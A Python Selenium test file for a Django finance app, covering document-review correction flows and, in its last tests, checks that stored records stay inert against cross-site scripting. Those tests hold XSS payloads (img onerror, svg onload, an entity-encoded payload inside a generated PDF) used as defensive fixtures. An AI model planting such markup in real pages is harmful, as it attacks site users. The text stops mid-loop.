import json
import os
import sys
import tempfile
import unittest
from contextlib import nullcontext
from datetime import date, datetime, timezone
from decimal import Decimal
from pathlib import Path

from django.conf import settings
from django.contrib.auth import get_user_model
from django.contrib.staticfiles.testing import StaticLiveServerTestCase
from django.db import connection
from django.test import Client, override_settings

from apps.expenses.models import StatementUpload
from apps.career.models import CareerResume
from apps.investments.models import InvestmentImportDocument
from apps.loans.models import Loan, LoanClosureDocument, LoanImportDocument
from apps.ml_engine.models import DocumentParserLearningMemory
from apps.mobility.models import BikeDocument, BikeProfile, BikeServiceRecord


RUN_BROWSER_TESTS = os.environ.get("ALFRED_RUN_BROWSER_TESTS", "").lower() in {"1", "true", "yes"}


@unittest.skipUnless(RUN_BROWSER_TESTS, "Set ALFRED_RUN_BROWSER_TESTS=true to run Selenium browser workflow tests.")
class DocumentReviewBrowserTests(StaticLiveServerTestCase):
    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        import threading
        from unittest.mock import patch
        from django.core.handlers.base import BaseHandler
        # Keep the shared-memory fallback without serializing real file-backed HTTP connections.
        shared_memory = connection.vendor == 'sqlite' and connection.creation.is_in_memory_db(str(connection.settings_dict['NAME']))
        request_turn = threading.Lock() if shared_memory else nullcontext()
        original_get_response = BaseHandler.get_response

        def serialized_response(handler, request):
            with request_turn:
                return original_get_response(handler, request)

        tracker = patch.object(BaseHandler, 'get_response', serialized_response)
        tracker.start()
        cls.addClassCleanup(tracker.stop)
        try:
            from selenium import webdriver
            from selenium.common.exceptions import WebDriverException
            from selenium.common.exceptions import StaleElementReferenceException
            from selenium.webdriver.common.by import By
            from selenium.webdriver.support.ui import Select
            from selenium.webdriver.support import expected_conditions as EC
            from selenium.webdriver.support.ui import WebDriverWait
        except ImportError as exc:
            raise unittest.SkipTest(f"Selenium is not installed: {exc}") from exc

        cls.By = By
        cls.EC = EC
        cls.Select = Select
        cls.StaleElementReferenceException = StaleElementReferenceException
        cls.WebDriverWait = WebDriverWait
        cls.WebDriverException = WebDriverException
        cls.selenium = cls._create_driver(webdriver)
        cls.selenium.set_window_size(1440, 1200)
        cls.selenium.set_script_timeout(45)
        cls.wait = WebDriverWait(cls.selenium, 45)  # sign-in alone took 31 s with six copies on one PC (2026-12-28); a shorter limit fails slow CI machines, not faults

    @classmethod
    def tearDownClass(cls):
        driver = getattr(cls, "selenium", None)
        if driver:
            driver.quit()
        super().tearDownClass()

    @classmethod
    def _create_driver(cls, webdriver):
        errors = []
        for browser_name, options in cls._browser_options():
            try:
                driver = getattr(webdriver, browser_name)(options=options)
            except Exception as exc:
                errors.append(f"{browser_name}: {exc}")
                continue
            # CI machines run on UTC, and forms take "today" from the browser, so match the server.
            driver.execute_cdp_cmd("Emulation.setTimezoneOverride", {"timezoneId": settings.TIME_ZONE})
            # Long pages show one part at a time (UI2-008): like a person, open the tab holding an element before using it.
            find = driver.find_element
            def find_element(by="id", value=None):
                element = find(by, value)
                driver.execute_script("const p=arguments[0].closest('[role=tabpanel][hidden]'); if(p) document.getElementById(p.getAttribute('aria-labelledby')).click();", element)
                return element
            driver.find_element = find_element
            return driver
        raise unittest.SkipTest(f"No Selenium browser driver available. Tried {'; '.join(errors)}")

    @classmethod
    def _browser_options(cls):
        from selenium.webdriver.chrome.options import Options as ChromeOptions
        from selenium.webdriver.edge.options import Options as EdgeOptions

        chrome = ChromeOptions()
        for argument in (
            "--headless=new",
            "--blink-settings=preferredColorScheme=1",  # light, as on GitHub, whatever theme this PC has
            "--disable-gpu",
            "--no-sandbox",
            "--disable-dev-shm-usage",
            "--window-size=1440,1200",
            # Fades read as empty text and smooth scrolling misplaces clicks, each failing a different test per run.
            "--force-prefers-reduced-motion",
            # The sharing dialog can only ever pick a made-up tab with this title, never this PC's screen.
            "--auto-select-tab-capture-source-by-title=ALFRED SYNTHETIC SHARE",
        ):
            chrome.add_argument(argument)
        chrome_binary = cls._first_existing(
            os.environ.get("CHROME_BINARY", ""),
            r"C:\Program Files\Google\Chrome\Application\chrome.exe",
            r"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe",
        )
        if chrome_binary:
            chrome.binary_location = chrome_binary
        chrome.set_capability("goog:loggingPrefs", {"browser": "ALL"})

        edge = EdgeOptions()
        for argument in (
            "--headless=new",
            "--disable-gpu",
            "--no-sandbox",
            "--disable-dev-shm-usage",
            "--window-size=1440,1200",
            "--force-prefers-reduced-motion",
        ):
            edge.add_argument(argument)
        edge_binary = cls._first_existing(
            os.environ.get("EDGE_BINARY", ""),
            r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
            r"C:\Program Files\Microsoft\Edge\Application\msedge.exe",
        )
        if edge_binary:
            edge.binary_location = edge_binary
        edge.set_capability("goog:loggingPrefs", {"browser": "ALL"})

        candidates = (("Chrome", chrome), ("Edge", edge))
        preferred = os.environ.get("ALFRED_BROWSER", "").strip().lower()
        if preferred:
            candidates = tuple((name, options) for name, options in candidates if name.lower() == preferred)
            if not candidates:
                raise unittest.SkipTest("ALFRED_BROWSER must be Chrome or Edge for Selenium browser tests.")
        return candidates

    @staticmethod
    def _first_existing(*paths):
        for path in paths:
            if path and Path(path).exists():
                return path
        return ""

    def setUp(self):
        # Its own limits folder, or attempts by other tests on this PC count here too.
        self.enterContext(override_settings(ALFRED_ABUSE_THROTTLE_DIR=str(Path(self.enterContext(
            tempfile.TemporaryDirectory(prefix="alfred-review-limits-", ignore_cleanup_errors=True))) / "runtime-limits")))
        user_model = get_user_model()
        self.user = user_model.objects.create_user(
            username="document_browser_user",
            password="Pass12345!",
            monthly_income=95000,
            rent_or_emi=24000,
            city="Bengaluru",
        )
        self.profile = BikeProfile.objects.create(
            user=self.user,
            display_name="Honda Activa 6G",
            make="Honda",
            model_name="Activa 6G",
            vehicle_type="scooter",
            bike_class="scooter",
            vehicle_number="KA03XY9999",
        )
        self.document = BikeDocument.objects.create(
            user=self.user,
            bike_profile=self.profile,
            bike_name=self.profile.display_name,
            vehicle_number=self.profile.vehicle_number,
            document_type="invoice",
            document_title="jagadamba-mobile-photo-invoice.png",
            parser_status="needs_review",
            parse_confidence=0.36,
            source_text="\n".join(
                [
                    "JAGADAMBA AUTOMOBILES",
                    "Mobile photo service bill",
                    "DATE 31-03-2026",
                    "KM 26021",
                    "Customer Payable 2432.92",
                ]
            ),
            extracted_payload={
                "extraction_method": "rapidocr_mobile_layout",
                "raw_text_excerpt": "DATE 31-03-2026 KM 26021 Customer Payable 2432.92",
                "invoice_review": {"recovered_edge_rows": 1, "compact_ocr_rows": 2},
                "extraction_review": {
                    "field_candidates": [
                        {
                            "field_type": "grand_total",
                            "field_name": "customer_payable",
                            "label": "Customer Payable",
                            "value": "2432.92",
                            "confidence": 0.93,
                            "source": "mobile_ocr",
                            "context": "Customer Payable 2432.92",
                            "page": 1,
                        },
                        {
                            "field_type": "document_date",
                            "field_name": "service_on",
                            "label": "Service On",
                            "value": "2026-03-31",
                            "confidence": 0.89,
                            "source": "mobile_ocr",
                            "context": "DATE 31-03-2026",
                            "page": 1,
                        },
                        {
                            "field_type": "odometer",
                            "field_name": "km",
                            "label": "KM",
                            "value": "26021",
                            "confidence": 0.87,
                            "source": "mobile_ocr",
                            "context": "KM 26021",
                            "page": 1,
                        },
                        {
                            "field_type": "service_center",
                            "field_name": "service_center",
                            "label": "Service Center",
                            "value": "Jagadamba Automobiles",
                            "confidence": 0.85,
                            "source": "mobile_ocr",
                            "context": "JAGADAMBA AUTOMOBILES",
                            "page": 1,
                        },
                    ],
                    "ocr_pages": [
                        {
                            "page": 1,
                            "width": 1000,
                            "height": 1400,
                            "preview": "DATE 31-03-2026 KM 26021 Customer Payable 2432.92",
                            "variant": "unknown_mobile_layout",
                            "regions": [
                                {
                                    "text": "DATE 31-03-2026 KM 26021",
                                    "confidence": 0.43,
                                    "bbox": [[24, 118], [620, 118], [620, 154], [24, 154]],
                                    "origin": "mobile_photo",
                                },
                                {
                                    "text": "Customer Payable 2432.92",
                                    "confidence": 0.4,
                                    "bbox": [[24, 380], [610, 380], [610, 418], [24, 418]],
                                    "origin": "mobile_photo",
                                },
                            ],
                        }
                    ],
                    "recovery_steps": [{"step": "unknown_layout_alias_review", "status": "mapped"}],
                    "attempts": [{"method": "rapidocr_mobile_layout", "quality": 0.72}],
                },
            },
        )
        self.record = BikeServiceRecord.objects.create(
            user=self.user,
            bike_profile=self.profile,
            bike_name=self.profile.display_name,
            vehicle_number=self.profile.vehicle_number,
            service_date=date(2026, 3, 20),
            service_center="Unknown Workshop",
            source_document=self.document,
            source_mode="bill_import",
        )

    def tearDown(self):
        result = getattr(getattr(self, "_outcome", None), "result", None)
        if result and any(self in (test, getattr(test, "test_case", None)) for test, _ in result.failures + result.errors):  # Sub-test failures are recorded under the sub-test.
            self._capture_browser_artifacts(failed=True)
        self._disable_live_refresh_timers()
        self._park_browser_between_tests()
        super().tearDown()

    def test_login_statement_upload_vehicle_setup_and_dashboard_refresh_browser_workflow(self):
        self._login_browser()

        self._prove_dashboard_live_refresh()
        self._upload_statement_from_document_center()
        self._submit_vehicle_setup_form()

    def test_vehicle_invoice_overlay_candidate_buttons_fill_and_save_correction(self):
        self._login_browser()
        self._open_document_center()

        self.wait.until(self.EC.presence_of_element_located((self.By.ID, "documentCenterRoot")))
        self.wait.until(
            lambda driver: "jagadamba-mobile-photo-invoice.png"
            in driver.find_element(self.By.ID, "documentReviewQueue").text
        )
        self._open_review_summary("How ALFRED read it")
        self._open_review_summary("Correct it yourself")

        self.wait.until(
            lambda driver: len(driver.find_elements(self.By.CSS_SELECTOR, "#documentReviewQueue svg rect")) >= 3
        )
        for field_name, value in (
            ("cost", "2432.92"),
            ("service_date", "2026-03-31"),
            ("odometer_km", "26021"),
            ("service_center", "Jagadamba Automobiles"),
        ):
            self._click_candidate(field_name, value)
            self.assertEqual(self._review_field(field_name).get_attribute("value"), value)

        self._assert_review_survives_live_refresh("vehicle_document")
        submit = self.wait.until(
            self.EC.presence_of_element_located(
                (
                    self.By.XPATH,
                    "//*[@id='documentReviewQueue']//form[contains(@id, 'review-form-vehicle_document')]//button[normalize-space()='Save correction']",
                )
            )
        )
        self.selenium.execute_script("arguments[0].scrollIntoView({block: 'center', behavior: 'instant'});", submit)
        submit.click()

        self.wait.until(
            lambda driver: BikeDocument.objects.get(pk=self.document.pk).parser_status == "parsed"
            or driver.execute_script("return Boolean(window.__lastCorrectionError);")
        )
        correction_error = self.selenium.execute_script("return window.__lastCorrectionError || '';")
        if correction_error:
            correction_request = self.selenium.execute_script("return window.__lastCorrectionRequest || '';")
            correction_result = self.selenium.execute_script("return window.__lastCorrectionResult || null;")
            self.fail(
                f"Correction POST failed: {correction_error}; request={correction_request}; result={correction_result}"
            )
        self.wait.until(
            lambda driver: "Nothing is waiting. ALFRED was sure about every file you added."
            in driver.find_element(self.By.ID, "documentReviewQueue").text
        )

        self.document.refresh_from_db()
        self.record.refresh_from_db()
        service_payload = self.document.extracted_payload["service_payload"]
        self.assertEqual(service_payload["service_center"], "Jagadamba Automobiles")
        self.assertEqual(service_payload["service_date"], "2026-03-31")
        self.assertEqual(service_payload["odometer_km"], 26021)
        self.assertAlmostEqual(service_payload["cost"], 2432.92)
        self.assertEqual(self.record.service_center, "Jagadamba Automobiles")
        self.assertEqual(str(self.record.service_date), "2026-03-31")
        self.assertEqual(self.record.odometer_km, 26021)
        self.assertEqual(self.record.cost, Decimal('2432.92'))
        self.assertEqual(
            self.record.parsed_payload["review_trace"]["accepted_corrections"]["service_center"],
            "Jagadamba Automobiles",
        )

    def test_statement_review_candidate_buttons_fill_and_save_correction(self):
        self.statement_upload = self._create_unknown_statement_upload()
        self._login_browser()
        self._open_document_center()

        self.wait.until(self.EC.presence_of_element_located((self.By.ID, "documentCenterRoot")))
        self.wait.until(
            lambda driver: "unknown-layout-bank-statement.pdf"
            in driver.find_element(self.By.ID, "documentReviewQueue").text
        )
        self._open_review_summary("How ALFRED read it")
        self._open_review_summary("Correct it yourself")

        for field_name, value in (
            ("bank_name", "HDFC Bank"),
            ("account_holder", "Selenium User"),
            ("account_number", "50100000000001"),
            ("statement_start", "2026-03-01"),
            ("statement_end", "2026-03-31"),
        ):
            self._click_candidate(field_name, value)
            self.assertEqual(
                self._review_field(field_name, scope="statement_document").get_attribute("value"),
                value,
            )

        self._assert_review_survives_live_refresh("statement_document")
        submit = self.wait.until(
            self.EC.presence_of_element_located(
                (
                    self.By.XPATH,
                    "//*[@id='documentReviewQueue']//form[contains(@id, 'review-form-statement_document')]//button[normalize-space()='Save correction']",
                )
            )
        )
        self.selenium.execute_script("arguments[0].scrollIntoView({block: 'center', behavior: 'instant'});", submit)
        submit.click()

        self.wait.until(
            lambda driver: StatementUpload.objects.get(pk=self.statement_upload.pk).parser_status == "parsed"
            or driver.execute_script("return Boolean(window.__lastCorrectionError);")
        )
        correction_error = self.selenium.execute_script("return window.__lastCorrectionError || '';")
        if correction_error:
            correction_request = self.selenium.execute_script("return window.__lastCorrectionRequest || '';")
            correction_result = self.selenium.execute_script("return window.__lastCorrectionResult || null;")
            self.fail(
                f"Statement correction POST failed: {correction_error}; request={correction_request}; result={correction_result}"
            )

        self.statement_upload.refresh_from_db()
        accepted = self.statement_upload.extracted_payload["accepted_corrections"]
        self.assertEqual(self.statement_upload.bank_name, "HDFC Bank")
        self.assertEqual(self.statement_upload.account_holder, "Selenium User")
        self.assertEqual(self.statement_upload.account_number, "50100000000001")
        self.assertEqual(str(self.statement_upload.statement_start), "2026-03-01")
        self.assertEqual(str(self.statement_upload.statement_end), "2026-03-31")
        self.assertTrue(self.statement_upload.extracted_payload["review_queue_resolved"])
        self.assertEqual(accepted["bank_name"], "HDFC Bank")

        self.wait.until(lambda driver: DocumentParserLearningMemory.objects.filter(scope="statement_document").exists())  # written just after the status, in the same request
        memory = DocumentParserLearningMemory.objects.get(
            scope="statement_document",
            last_resolution="accepted_correction",
        )
        self.assertTrue(
            {"bank_name", "account_holder", "account_number", "statement_start", "statement_end"}.issubset(
                set(memory.accepted_field_hints)
            )
        )

    def _save_family_correction_in_browser(self, scope, record, corrections):
        self._login_browser()
        self._open_document_center()
        form_id = f"review-form-{scope}-{record.pk}"
        def open_correction(driver):
            try:
                current = driver.find_element(self.By.ID, form_id)
                summary = current.find_element(self.By.XPATH, "../summary")
                driver.execute_script("arguments[0].scrollIntoView({block:'center', behavior:'instant'});", summary)
                if not current.find_element(self.By.XPATH, "..").get_attribute("open"):
                    summary.click()
                return current
            except self.StaleElementReferenceException:
                return False  # Initial live render can replace a still-closed form.
        self.wait.until(self.EC.presence_of_element_located((self.By.ID, form_id)))
        form = self.wait.until(open_correction)
        for name, value in corrections.items():
            field = self._review_field(name, scope=scope)
            self.selenium.execute_script("arguments[0].scrollIntoView({block:'center', behavior:'instant'});", field)
            field.clear()
            field.send_keys(value)
            self.assertEqual(field.get_attribute("value"), value)
        self._assert_review_survives_live_refresh(scope)
        submit = form.find_element(self.By.CSS_SELECTOR, "button[type=submit]")
        self.selenium.execute_script("arguments[0].scrollIntoView({block:'center', behavior:'instant'});", submit)
        submit.click()
        if scope in ('loan_document', 'investment_document'):
            self.wait.until(lambda _: all(str(type(record).objects.get(pk=record.pk).extracted_payload
                .get('accepted_corrections', {}).get(name)) == value for name, value in corrections.items()))
        else:
            self.wait.until(lambda driver: type(record).objects.get(pk=record.pk).extracted_payload.get("review_queue_resolved"))
        record.refresh_from_db()
        for name, value in corrections.items():
            self.assertEqual(str(record.extracted_payload["accepted_corrections"][name]), value)
        if scope in ('loan_document', 'investment_document'):
            self.assertEqual(record.extracted_payload['import_review']['state'], 'pending')
            self.assertFalse(record.extracted_payload.get('review_queue_resolved'))
            links = record.linked_loans if scope == 'loan_document' else record.linked_investments
            self.assertFalse(links.exists())
            self.selenium.refresh()
            self.wait.until(self.EC.presence_of_element_located((self.By.ID, form_id)))
            return
        self.selenium.refresh()
        self.wait.until(self.EC.presence_of_element_located((self.By.ID, "documentCenterRoot")))
        if scope != "loan_closure_document":
            self.wait.until(lambda driver: record.file_name in driver.find_element(self.By.ID, "documentCenterRoot").text)
        self.assertFalse(self.selenium.find_elements(self.By.ID, form_id))

    def _confirm_first_investment_in_browser(self, document):
        from apps.investments.models import Investment
        before = list(Investment.objects.filter(user=self.user).values())
        self.selenium.get(self.live_server_url + f'/investments/import-uploads/{document.pk}/review/')
        self.wait.until(self.EC.presence_of_element_located((self.By.ID, 'investmentReview0-currency')))
        self.Select(self.selenium.find_element(self.By.ID, 'investmentReview0-currency')).select_by_value('INR')
        for name in ('monthly_sip', 'annual_return_rate'):
            field = self.selenium.find_element(self.By.ID, f'investmentReview0-{name}')
            field.clear()
            field.send_keys('0')
        for field in self.selenium.find_elements(self.By.CSS_SELECTOR, 'input[type="checkbox"][name^="row-0-reviewed-"]'):
            self.selenium.execute_script("arguments[0].scrollIntoView({block:'center'})", field)
            field.click()
        for index, field in enumerate(self.selenium.find_elements(self.By.CSS_SELECTOR, 'select[name$="-action"]')):
            self.Select(field).select_by_value('create' if index == 0 else 'skip')
        save = self.selenium.find_element(self.By.CSS_SELECTOR, 'button[value="save"]')
        revision = self.selenium.find_element(self.By.NAME, 'revision').get_attribute('value')
        self.selenium.execute_script("arguments[0].scrollIntoView({block:'center'})", save)
        save.click()
        self.wait.until(lambda _: self.selenium.execute_script(
            "return document.querySelector('input[name=revision]')?.value === arguments[0]",
            str(int(revision) + 1)))
        self.wait.until(self.EC.presence_of_element_located((self.By.ID, 'investmentReview0-currency')))
        self.wait.until(lambda _: self.selenium.find_element(self.By.ID, 'investmentReview0-currency')
                        .get_attribute('value') == 'INR' and
                        self.selenium.find_element(self.By.CSS_SELECTOR, 'button[value="confirm"]').is_enabled())
        self.assertEqual(list(Investment.objects.filter(user=self.user).values()), before)
        checkbox = self.selenium.find_element(self.By.NAME, 'reviewed')
        self.selenium.execute_script("arguments[0].scrollIntoView({block:'center'})", checkbox)
        checkbox.click()
        self.selenium.find_element(self.By.CSS_SELECTOR, 'button[value="confirm"]').click()
        self.wait.until(lambda _: self.selenium.execute_script(
            "return document.querySelector('main')?.innerText.includes('Investment review confirmed.')"))
        document.refresh_from_db()
        self.assertEqual(document.extracted_payload['import_review']['state'], 'confirmed')

    def test_resume_review_form_preserves_and_saves_decimal_experience(self):
        resume = CareerResume.objects.create(user=self.user, file_name="checked-resume.txt",
                                            parser_status="needs_review", parse_confidence=0.2)
        self._save_family_correction_in_browser("resume_document", resume, {
            "role": "Backend Developer", "experience_years": "5.5", "skills": "Java, Spring Boot, SQL",
        })
        self.assertEqual(resume.extracted_payload["experience_years"], 5.5)
        self.assertEqual(resume.parser_status, "parsed")

    def test_loan_review_form_preserves_and_saves_checked_fields(self):
        document = LoanImportDocument.objects.create(user=self.user, file_name="checked-loan.pdf",
                                                     parser_status="needs_review", parse_confidence=0.2)
        self._save_family_correction_in_browser("loan_document", document, {
            "lender": "Test Bank", "loan_account_number": "TEST-LOAN-042", "document_type": "sanction_letter",
        })

    def test_closure_review_rounds_money_and_preserves_source_amount(self):
        loan = Loan.objects.create(
            user=self.user, lender="Test Bank", loan_account_number="TEST-CLOSURE-042",
            principal="1000.00", remaining_balance="500.00", emi="100.00",
            interest_rate=0, start_date=date(2026, 1, 1),
        )
        document = LoanClosureDocument.objects.create(
            loan=loan, file_name="checked-closure.pdf", parser_status="needs_review",
            parse_confidence=.2, closure_amount="1.00",
            extracted_payload={"raw_source_amount": "2.675"},
        )
        self._save_family_correction_in_browser("loan_closure_document", document, {"closure_amount": "2.675"})
        self.assertEqual(document.closure_amount, Decimal("2.68"))
        self.assertEqual(document.foreclosure_snapshot.total_amount_payable, Decimal("2.68"))
        self.assertEqual(document.extracted_payload["raw_source_amount"], "2.675")
        loan.refresh_from_db()
        self.assertEqual(loan.remaining_balance, Decimal("500.00"))
        self.selenium.get(self.live_server_url + "/loans/")
        self.wait.until(lambda driver: "checked-closure.pdf" in driver.find_element(self.By.ID, "loanClosureActivity").text)
        closure_row = self.selenium.find_element(self.By.XPATH, "//*[contains(text(), 'checked-closure.pdf')]")
        self.selenium.execute_script("arguments[0].scrollIntoView({block:'center', behavior:'instant'});", closure_row)
        self._capture_browser_artifacts()

    def test_uncertain_investment_table_upload_requires_owned_source_correction(self):
        from scripts.exercise_materialized_cache_traffic import _offline_fixture_patches
        from tests.test_investment_layout_acceptance import GROWW_TABLE, table_pdf

        self.enterContext(_offline_fixture_patches())
        directory = Path(self.enterContext(tempfile.TemporaryDirectory(prefix='alfred-table-review-')))
        pdf = directory / 'synthetic-uncertain-table.pdf'
        pdf.write_bytes(table_pdf(GROWW_TABLE.replace('110.20', '11O.20')))
        self._login_browser()
        self.selenium.get(self.live_server_url + '/investments/')
        self.wait.until(self.EC.presence_of_element_located((self.By.ID, 'investmentPdfFiles')))
        self.selenium.find_element(self.By.ID, 'investmentPdfFiles').send_keys(str(pdf))
        upload = self.selenium.find_element(self.By.ID, 'uploadInvestmentPdfBtn')
        self.selenium.execute_script("arguments[0].scrollIntoView({block:'center',behavior:'instant'})", upload)
        self.wait.until(self.EC.element_to_be_clickable((self.By.ID, 'uploadInvestmentPdfBtn'))).click()
        # The upload waits for the parser, which may use its whole time limit on a busy machine.
        self.WebDriverWait(self.selenium, max(20, settings.ALFRED_UPLOAD_PARSER_SECONDS) + 10).until(
            lambda _: InvestmentImportDocument.objects.filter(user=self.user, file_name=pdf.name).exists())
        document = InvestmentImportDocument.objects.get(user=self.user, file_name=pdf.name)
        self.assertEqual(document.parser_status, 'needs_review')
        self.assertFalse(document.linked_investments.exists())
        self.wait.until(lambda _: self.selenium.find_elements(self.By.CSS_SELECTOR,
            f'a[href="/investments/import-uploads/{document.pk}/review/"]'))
        self._save_family_correction_in_browser('investment_document', document, {
            'asset_name': 'Synthetic Alpha Fund', 'asset_type': 'mutual_fund',
            'account_number': 'SYNTH-A', 'invested_amount': '100.25', 'current_value': '110.20',
        })
        self._confirm_first_investment_in_browser(document)
        row = document.linked_investments.get()
        self.assertEqual(row.current_value, Decimal('110.20'))
        self.assertEqual(row.account_number, 'SYNTH-A')
        self.assertIn('11O.20', document.extracted_text)
        self.selenium.get(self.live_server_url + '/investments/')
        self.wait.until(lambda _: 'Synthetic Alpha Fund' in self.selenium.find_element(self.By.ID, 'investmentPositionsBody').text)
        self._capture_browser_artifacts()

    def test_investment_review_rounds_money_and_preserves_source_evidence(self):
        from django.core.files.uploadedfile import SimpleUploadedFile
        from scripts.exercise_materialized_cache_traffic import _offline_fixture_patches

        self.enterContext(_offline_fixture_patches())
        document = InvestmentImportDocument.objects.create(
            user=self.user, file_name="checked-investment.pdf", parser_status="needs_review",
            uploaded_file=SimpleUploadedFile('checked-investment.pdf', b'%PDF synthetic retained source'),
            parse_confidence=.2, extracted_payload={"raw_source_amount": "2.675"},
        )
        self._save_family_correction_in_browser("investment_document", document, {
            "asset_name": "Checked Cash", "asset_type": "cash",
            "invested_amount": "2.675", "current_value": "3.075",
        })
        self._confirm_first_investment_in_browser(document)
        holding = document.linked_investments.get()
        self.assertEqual(holding.invested_amount, Decimal("2.68"))
        self.assertEqual(holding.current_value, Decimal("3.08"))
        self.assertEqual(document.extracted_payload["raw_source_amount"], "2.675")
        payload = self.selenium.execute_async_script(
            "const done=arguments[0]; fetch('/api/investments/').then(r=>r.json()).then(done);"
        )
        rows = payload if isinstance(payload, list) else payload["results"]
        position = next(item for item in rows if item["id"] == holding.pk)
        self.assertEqual(position["current_value"], 3.08)
        self.assertEqual(position["invested_amount"], 2.68)
        self.assertEqual(position["gain_loss"], .4)
        self._capture_browser_artifacts()

    XSS_MARKUP = '<img src=x onerror="window.__alfredXss=(window.__alfredXss||0)+1">'

    def _settle_and_read_xss_state(self):
        """Give async image errors time to fire, then report what actually executed."""
        self.selenium.execute_async_script("setTimeout(arguments[arguments.length-1], 1200)")
        return self.selenium.execute_script(
            "return {executed: window.__alfredXss || 0,"
            " injected: document.querySelectorAll('img[src=\"x\" i], svg[onload]').length,"
            " path: location.pathname}")

    def _assert_last_import_panel_is_inert(self, expected_text):
        self.selenium.get(f"{self.live_server_url}/expenses/")
        self.wait.until(lambda driver: "Last file:" in driver.find_element(self.By.ID, "lastUploadMeta").text)
        state = self._settle_and_read_xss_state()
        # Each stage reports its own failure, so the file and PDF paths are proven separately.
        with self.subTest(expected=expected_text):
            self.assertEqual(state["executed"], 0, state)
            self.assertEqual(state["injected"], 0, state)
            self.assertIn(expected_text, self.selenium.find_element(self.By.ID, "lastUploadMeta").text)

    def test_hostile_statement_metadata_renders_as_inert_text(self):
        from tests import pdf_maker
        from django.core.files.uploadedfile import SimpleUploadedFile

        self._install_authenticated_session_cookie()
        # A row saved before server-side validation must still render as plain text.
        StatementUpload.objects.create(
            user=self.user, source="<svg onload=__alfredXss=1>", file_name=self.XSS_MARKUP + ".pdf",
            bank_name=self.XSS_MARKUP, institution_name=self.XSS_MARKUP, account_holder=self.XSS_MARKUP,
            account_number=self.XSS_MARKUP, parser_status="needs_review", parse_confidence=0.4,
        )
        self._assert_last_import_panel_is_inert("<img src=x onerror=")

        # The real path: markup inside a PDF, parsed and imported through the API.
        # Stop the page's polling first: the live server shares this test's database connection.
        self.selenium.get("about:blank")
        StatementUpload.objects.filter(user=self.user).delete()
        payload = "".join(f"&#{ord(char)};" for char in "window.__alfredXss=(1)")
        with pdf_maker.open() as document:
            page = document.new_page(width=1400)
            for index, line in enumerate(("HDFC BANK", f"MR <IMG SRC=X ONERROR={payload}>", "Account Number: 123456789012")):
                page.insert_text((20, 60 + index * 20), line, fontsize=7)
            raw = document.tobytes()
        client = Client()
        client.force_login(self.user)
        response = client.post("/api/expenses/import-statement/", {
            "statement": SimpleUploadedFile("ordinary-statement.pdf", raw, content_type="application/pdf")})
        self.assertEqual(response.status_code, 201, response.content)
        self._assert_last_import_panel_is_inert("ordinary-statement.pdf")

        # A legitimate holder still displays exactly.
        self.selenium.get("about:blank")
        StatementUpload.objects.filter(user=self.user).delete()
        StatementUpload.objects.create(user=self.user, source="bank_statement", file_name="Rahul & Sons (Jan).pdf",
                                       account_holder="Anne-Marie D'Souza", account_number="123456789012",
                                       parser_status="parsed", parse_confidence=0.9)
        self._assert_last_import_panel_is_inert("Anne-Marie D'Souza")
        panel = self.selenium.find_element(self.By.ID, "lastUploadMeta").text
        self.assertIn("Rahul & Sons (Jan).pdf", panel)
        self.assertIn("****9012", panel)
        self.assertIn("no transactions added yet", panel)

    def test_hostile_records_stay_inert_and_pages_respect_csp(self):
        from django.test import override_settings
        from apps.expenses.models import BankAccount, Expense
        from apps.family.models import Dependent
        from apps.investments.models import Investment

        markup = self.XSS_MARKUP
        short_markup = "<img src=x onerror=__alfredXss=1>"
        self.user.first_name = markup
        self.user.city = markup
        self.user.save(update_fields=["first_name", "city"])
        account = BankAccount.objects.create(user=self.user, bank_name=markup, nickname=markup, account_holder=markup,
                                             account_number="12345678", current_balance=Decimal("1000"))
        for day in (1, 2, 3):
            Expense.objects.create(user=self.user, bank_account=account, amount=Decimal("100"), category="shopping",
                                   classification="expense", direction="debit", transaction_date=date(2026, 3, day),
                                   merchant=markup, description=markup, raw_description=markup,
                                   company_name=markup, counterparty=markup, external_reference=short_markup)
        StatementUpload.objects.create(user=self.user, bank_account=account, source="bank_statement", file_name=markup + ".pdf",
                                       account_holder=markup, bank_name=markup, institution_name=markup,
                                       parser_status="needs_review", parse_confidence=0.4, extracted_payload={
                                           "parser_notes": markup, "raw_text_excerpt": markup,
                                           "accepted_corrections": {"account_holder": markup},
                                           "extraction_review": {"field_candidates": [{
                                               "field_type": "holder", "field_name": "account_holder", "label": markup,
                                               "value": markup, "context": markup, "source": markup}]}})
        Loan.objects.create(user=self.user, loan_type="home", lender=markup, loan_account_number=short_markup,
                            principal=Decimal("100000"), interest_rate=9, emi=Decimal("2000"), tenure_months=60,
                            remaining_balance=Decimal("90000"), start_date=date(2025, 1, 1), notes=markup)
        Investment.objects.create(user=self.user, asset_type="equity", asset_name=markup, institution=markup,
                                  account_number="1", invested_amount=Decimal("100"), current_value=Decimal("150"), notes=markup)
        Dependent.objects.create(user=self.user, name=short_markup, age=5, relation=short_markup)
        # A failed or slow API must not pass as "nothing executed": these pages must show the text.
        must_render = {"/expenses/", "/loans/", "/investments/", "/documents/"}

        pages = ("/dashboard/", "/expenses/", "/budgets/", "/loans/", "/investments/", "/family/", "/career/",
                 "/behavioral/", "/relationship/", "/risk/", "/mobility/", "/bike-service/",
                 "/recommendations/", "/tax-optimizer/", "/documents/", "/settings/", "/ai/insights/", "/admin/login/",
                 "/", "/briefing/", "/automations/", "/research/", "/reports/", "/settings/diagnostics/", "/phone/approve/", "/m/")
        quotas = dict(ALFRED_API_ACCOUNT_LIMIT=10 ** 6, ALFRED_API_GLOBAL_LIMIT=10 ** 6,
                      ALFRED_EXPENSIVE_ACCOUNT_LIMIT=10 ** 6, ALFRED_EXPENSIVE_GLOBAL_LIMIT=10 ** 6)
        unsafe, csp_refused = [], []
        # Public market lookups would hit the internet and hold the one shared request turn for 15-30 seconds;
        # this test is about markup staying inert, so every public source answers as unavailable.
        from unittest.mock import patch
        from alfred_ai.services.public_http import PublicHTTPError
        offline = patch("alfred_ai.services.public_http.request", side_effect=PublicHTTPError("offline in this test"))
        with override_settings(**quotas), offline:
            self._install_authenticated_session_cookie()
            self.selenium.get_log("browser")
            for path in pages:
                self.selenium.get(f"{self.live_server_url}{path}")
                if path in must_render:
                    self.wait.until(lambda driver: "<img src=x" in driver.find_element(self.By.TAG_NAME, "body").text, path)
                state = self._settle_and_read_xss_state()
                if state["executed"] or state["injected"]:
                    unsafe.append(state)
                for entry in self.selenium.get_log("browser"):
                    message = entry.get("message", "")
                    if "Content Security Policy" not in message and "Content-Security-Policy" not in message:
